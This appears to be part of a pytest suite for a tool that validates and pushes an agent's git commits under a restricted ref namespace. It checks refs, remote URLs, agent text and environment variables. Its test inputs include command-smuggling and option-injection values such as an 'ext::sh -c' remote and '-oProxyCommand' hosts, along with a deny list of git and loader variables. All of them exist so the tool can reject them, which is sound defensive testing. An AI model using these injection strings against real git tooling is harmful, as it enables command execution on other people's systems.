        assert secret[at:at + piece] not in text, (secret[at:at + piece], text[-80:])


class _RemoteSaysOtherwise(SubprocessSafeGit):
    def __init__(self, answer: bytes) -> None:
        super().__init__()
        self.answer = answer

    def run(self, args, **kw):
        proc = super().run(args, **kw)
        if "ls-remote" in args:
            return subprocess.CompletedProcess(proc.args, 0, self.answer, b"")
        return proc


@pytest.mark.parametrize("answer", [
    b"b" * 40 + b"\trefs/celmis/KEY-1-a1\n",
    b"",
    b"PLACEHOLDER\trefs/celmis/KEY-1-a1-other\n",
])
def test_a_push_is_not_believed_unless_the_remote_shows_the_expected_commit(world, answer):
    commit(world.src, "edit", {"app.py": "x = 7\n"})
    world.clone()
    patch, data = world.series()
    shas = world.build(patch, data)
    liar = _RemoteSaysOtherwise(answer.replace(b"PLACEHOLDER", shas[-1].encode()))
    with pytest.raises(PushNotVerified):
        push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", shas[-1], None,
                     schemes=TEST_SCHEMES, git=liar)


def test_a_retry_replaces_its_own_celmis_ref_but_a_branch_is_never_forced(world):
    commit(world.src, "first try", {"app.py": "x = 8\n"})
    world.clone()
    first = world.build(*world.series())[-1]
    sh(world.src, "reset", "-q", "--hard", world.base)
    commit(world.src, "second try", {"app.py": "x = 9\n"})
    second = world.build(*world.series())[-1]

    for sha in (first, second):
        push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", sha, None,
                     schemes=TEST_SCHEMES, git=world.git)
    assert world.remote_refs().split()[1] == second

    branch = attempt_ref("KEY-1", 1, as_branch=True)
    assert push_commits(world.bare, world.remote_url(), branch, first, None, as_branch=True,
                        schemes=TEST_SCHEMES, git=world.git) == "refs/heads/celmis/KEY-1-a1"
    with pytest.raises(PushFailed):
        push_commits(world.bare, world.remote_url(), branch, second, None, as_branch=True,
                     schemes=TEST_SCHEMES, git=world.git)


@pytest.mark.parametrize("ref", [
    "refs/celmis/../heads/main", "refs/celmis/a b", "refs/heads/main", "main", "refs/celmis/",
    "refs/celmis/x.lock", "refs/celmis/.hidden", "refs/celmis/a//b", "refs/celmis/a@{1}",
    "celmis/KEY-1-a1", "refs/heads/celmis/KEY-1-a1", "-f", "refs/celmis/a\nb",
    # Each rule of `git check-ref-format`, and a trailing newline `$` lets through.
    "refs/celmis/a\n", "refs/celmis/a.lock/b", "refs/celmis/b/c.lock", "refs/celmis/a/",
    "refs/celmis/a.", "refs/celmis/a/.b", "refs/celmis/a..b", "refs/celmis/a\x7f",
    "refs/celmis/a\x01b", "refs/celmis/a~1", "refs/celmis/a^", "refs/celmis/a:b",
    "refs/celmis/a?", "refs/celmis/a*", "refs/celmis/a[b", "refs/celmis/a\\b",
    "refs/celmis/@", "refs/celmis//a",
])
def test_a_ref_outside_the_celmis_namespace_or_with_a_trick_in_it_is_refused(ref, world):
    with pytest.raises(InvalidRef):
        check_ref(ref)
    with pytest.raises(InvalidRef):
        push_commits(world.tmp, world.remote_url(), ref, "a" * 40, TOKEN,
                     schemes=TEST_SCHEMES, git=world.git)
    assert world.git.calls == []


def test_a_branch_is_pushed_only_when_asked_for_and_only_under_celmis():
    assert check_ref("refs/celmis/KEY-1-a1") == "refs/celmis/KEY-1-a1"
    assert check_ref("celmis/KEY-1-a1", as_branch=True) == "refs/heads/celmis/KEY-1-a1"
    for ref in ("main", "refs/celmis/KEY-1-a1", "celmis/../main", "feature/x", "celmis/a\n",
                "celmis/a.lock/b", "celmis/", "celmis/a/"):
        with pytest.raises(InvalidRef):
            check_ref(ref, as_branch=True)
    assert attempt_ref("PROJ-12", 3) == "refs/celmis/PROJ-12-a3"
    for key, n in (("PROJ 1", 1), ("../x", 1), ("K", 0), ("K", True), ("K\n", 1)):
        with pytest.raises((InvalidRef, PatchRefused)):
            attempt_ref(key, n)


@pytest.mark.parametrize(("what", "call"), [
    ("sha", lambda w: push_commits(w.tmp, w.remote_url(), "refs/celmis/K-a1", "a" * 40 + "\n",
                                   None, schemes=TEST_SCHEMES, git=w.git)),
    ("sha", lambda w: build_commits(w.tmp, "a" * 40 + "\n", PatchFile(repo_slug="o/r",
                                    sha256="0" * 64, commits=0), b"", run_id="r",
                                    task_key="K", agent_summary="", git=w.git)),
    ("key", lambda w: compose_message(task_key="K\n", run_id="r", index=1, total=1,
                                      agent_text="")),
    ("run", lambda w: compose_message(task_key="K", run_id="r\n", index=1, total=1,
                                      agent_text="")),
])
def test_a_trailing_newline_is_not_part_of_a_valid_id(world, what, call):
    with pytest.raises(PatchRefused):
        call(world)
    assert world.git.calls == []


@pytest.mark.parametrize("url", [
    "https://x-access-token:secret@github.com/o/r.git", "https://user@github.com/o/r.git",
    "https://github.com/o/r.git?access_token=secret", "https://github.com/o/r.git#frag",
    "http://github.com/o/r.git", "ext::sh -c touch% /tmp/x", "-uhttps://github.com/o/r",
    "git://github.com/o/r.git", "file:///tmp/r.git", "/tmp/r.git", "https://github.com/o/r .git",
    "ssh://git:pw@github.com/o/r.git",
    # A host or user that reads as an option, in every URL form.
    "ssh://-oProxyCommand=x/o/r.git", "ssh://git@-oProxyCommand=x/o/r.git",
    "ssh://-oProxyCommand@github.com/o/r.git", "ssh://git@-host/o/r.git",
    "git@-oProxyCommand:o/r.git", "-user@github.com:o/r.git", "https://-host.test/o/r.git",
    "ssh://git@github.com:x/o/r.git",
    # The same, percent-encoded, or in brackets urlsplit itself refuses.
    "ssh://%2DoProxyCommand=x/o/r.git", "ssh://%2doProxyCommand=x/o/r.git",
    "ssh://%2Duser@github.com/o/r.git", "https://%2Dhost.test/o/r.git",
    "ssh://[-oProxyCommand=x]/r", "ssh://git@[-oProxyCommand=x]/r", "https://[x/o/r.git",
])
def test_a_remote_with_a_credential_or_an_unexpected_transport_is_refused(url):
    with pytest.raises(RemoteRefused):
        check_remote(url)


def test_a_plain_remote_is_accepted_and_a_token_goes_over_https_only(world):
    assert check_remote("https://github.com/o/r.git") == "https"
    assert check_remote("git@github.com:o/r.git") == "ssh"
    assert check_remote("ssh://git@github.com/o/r.git") == "ssh"
    assert check_remote("ssh://git@[::1]/o/r.git") == "ssh"
    with pytest.raises(RemoteRefused, match="https only"):
        push_commits(world.tmp, "git@github.com:o/r.git", "refs/celmis/K-a1", "a" * 40, TOKEN,
                     git=world.git)
    assert world.git.calls == []


def test_inspect_reads_what_git_reads(world):
    (world.src / "tool.sh").write_text("echo\n")
    (world.src / "old").mkdir()
    (world.src / "old" / "name.txt").write_text("".join(f"line {i}\n" for i in range(20)))
    world.base = commit(world.src, "more base", {})
    world.clone()
    (world.src / "tool.sh").chmod(0o755)
    sh(world.src, "mv", "old/name.txt", "old/renamed.txt")
    (world.src / "data.bin").write_bytes(b"\0\1\2binary")
    (world.src / "README.md").unlink()
    (world.src / "link").symlink_to("app.py")
    commit(world.src, "many kinds", {})
    _patch, data = world.series()

    changes = {c.path: c for c in inspect(data, bare_repo=world.bare, git=world.git)}
    assert changes["tool.sh"].old_mode == "100644" and changes["tool.sh"].new_mode == "100755"
    assert changes["old/renamed.txt"].change == "rename"
    assert changes["old/renamed.txt"].old_path == "old/name.txt"
    assert changes["data.bin"].binary and changes["data.bin"].added is None
    assert changes["README.md"].change == "delete" and changes["README.md"].deleted == 1
    assert changes["link"].symlink and changes["link"].new_mode == "120000"
    # Only reading: no ref, no index, no work tree came of it.
    assert not (world.bare / "index").exists()


def test_a_report_git_does_not_print_refuses_the_series():
    with pytest.raises(PatchRefused):
        parse_apply_report(b"1\t0\ta.txt\0 create mode 120000 other.txt\n")
    with pytest.raises(PatchRefused):
        parse_apply_report(b"1\t0\ta\nb\0")
    with pytest.raises(PatchRefused):
        parse_apply_report(b"1\t0\ta.txt\0 something new a.txt\n")
    [moved] = parse_apply_report(b"0\t0\tx/{y}/new\0 rename x/{y}/{old => new} (90%)\n"
                                 b" mode change 100644 => 120000\n")
    assert moved.old_path == "x/{y}/old" and moved.symlink


@pytest.mark.parametrize("text", [
    "Fixes ENG-123", "Closes PROJ-42", "Resolves ABC-1", "fixes: ENG-9", "FIXED ENG-10",
    "Closing ENG-11", "Completes ENG-12", "completed: ENG-13", "Implements ENG-14",
    "implementing ENG-15", "Linear issue ENG-16", "Ref ENG-17", "refs ENG-18",
    "References ENG-19", "Part of ENG-20", "contributes to ENG-21", "Toward ENG-22",
    "towards ENG-23", "Closes issue #24", "Fixes issues #25, #26 and #27",
    "Fixes ENG-28, ENG-29 and ENG-30", "resolving MY_PROJ-31", "fixes gh-29", "Closes Gh-30",
])
def test_a_keyword_that_moves_a_tracker_issue_goes_with_the_issue_it_names(text):
    cleaned = clean_agent_text(f"Did the work. {text}. Thanks")
    assert cleaned.startswith("Did the work.") and cleaned.endswith("Thanks")
    for number in range(9, 32):
        assert f"-{number}" not in cleaned and f"#{number}" not in cleaned, cleaned
    low = cleaned.lower()
    for word in ("fix", "clos", "resolv", "complet", "implement", "linear issue", "ref",
                 "part of", "contributes", "toward"):
        assert word not in low, cleaned


@pytest.mark.parametrize("text", [
    "Fix UTF-8 decoding", "Fixes SHA-256 hashing of the series", "Resolve ISO-8601 dates",
    "fix utf-8 decoding", "Refs RFC-3986 for the URL rules", "Implement eng-7 as prose",
])
def test_a_standard_or_a_lower_case_word_after_a_keyword_is_prose_not_an_issue(text):
    assert clean_agent_text(text) == text


def test_a_tracker_key_still_goes_with_its_keyword_even_beside_a_standard():
    assert clean_agent_text("Fixes ENG-123") == ""
    cleaned = clean_agent_text("Done. Fixes SHA-256 and ENG-5. Thanks")
    assert "ENG-5" not in cleaned and cleaned.startswith("Done.") and cleaned.endswith("Thanks")


def test_the_agents_text_loses_every_keyword_that_acts_elsewhere():
    text = clean_agent_text(
        "Fix: done.\nFIXES #1, Resolved: o/r#2, closing gl/sub/proj!3, fixes GH-4,\n"
        "Closes https://github.com/o/r/issues/5\n[Skip CI] [ci skip] [no ci] [skip actions]\n"
        "skip-checks: true\nPROJ-1 #resolve #comment hi\n"
        "  co-AUTHORED-by: X <x@y>\nAgent-Run: forged\nSigned-off-by: Y <y@z>\n"
        "[sk[skip ci]ip ci] \x1b[31mred\x00\r\nkept")
    low = text.lower()
    for gone in ("fixes", "resolved", "closing", "closes", "gh-4", "#1", "o/r#2", "!3",
                 "issues/5", "skip", "no ci", "#resolve", "#comment", "authored", "agent-run",
                 "signed", "\x1b", "\x00", "\r"):
        assert gone not in low, (gone, text)
    assert "Fix: done." in text and "kept" in text and "PROJ-1" in text


def test_factory_git_refuses_to_run_until_safe_git_is_wired(world):
    previous = gitops.set_safe_git(None)
    try:
        with pytest.raises(NotImplementedError, match=NOT_WIRED):
            gitops.get_safe_git().run(["status"], git_dir=world.tmp, timeout=1)
        commit(world.src, "edit", {"app.py": "x = 10\n"})
        world.clone()
        patch, data = world.series()
        with pytest.raises(NotImplementedError, match="not wired"):
            build_commits(world.bare, world.base, patch, data, run_id="r", task_key="K",
                          agent_summary="")
        tested = SubprocessSafeGit()
        gitops.set_safe_git(tested)
        assert len(build_commits(world.bare, world.base, patch, data, run_id="r",
                                 task_key="K", agent_summary="")) == 1
        assert tested.calls
    finally:
        gitops.set_safe_git(previous)


@pytest.mark.parametrize("name", ["GIT_DIR", "GIT_CONFIG_PARAMETERS", "GIT_SSH_COMMAND",
                                  "GIT_CONFIG_GLOBAL", "LD_PRELOAD", "HOME"])
def test_a_caller_cannot_hand_git_a_variable_outside_the_allowlist(name):
    with pytest.raises(ValueError):
        check_env_extra({name: "x"})
    with pytest.raises(ValueError):
        check_env_extra({"CELMIS_GIT_PW": "a\nb"})
